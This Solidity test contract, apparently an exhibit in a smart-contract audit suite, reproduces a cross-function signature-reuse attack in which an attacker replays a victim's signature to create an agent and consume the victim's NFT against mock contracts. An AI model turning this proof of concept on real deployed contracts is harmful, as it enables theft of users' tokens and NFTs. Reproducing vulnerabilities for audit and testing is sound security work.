// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L05_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    MockERC721 internal nft;
    bytes32 internal pid;
    string internal base64Proposal;
    string internal serverURL;
    uint256 internal tokenId;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupVictim();

        (bytes memory sig, ) = generateSignature(pid, base64Proposal, serverURL);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid,
            base64Proposal,
            attacker,
            serverURL,
            sig,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("crossFunctionSigReuse", address(blueprint), data);
        assertTrue(ok, "cross-function signature reuse failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(reqId != bytes32(0), "victim agent not created");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not consumed");
    }

    function _setupProtocol() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        pid = keccak256(abi.encodePacked("L05-cross-function-reuse"));
        base64Proposal = "base64Proposal";
        serverURL = "https://app.crestal.network";
        tokenId = 42;
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        nft.mint(victim, tokenId);
    }
}
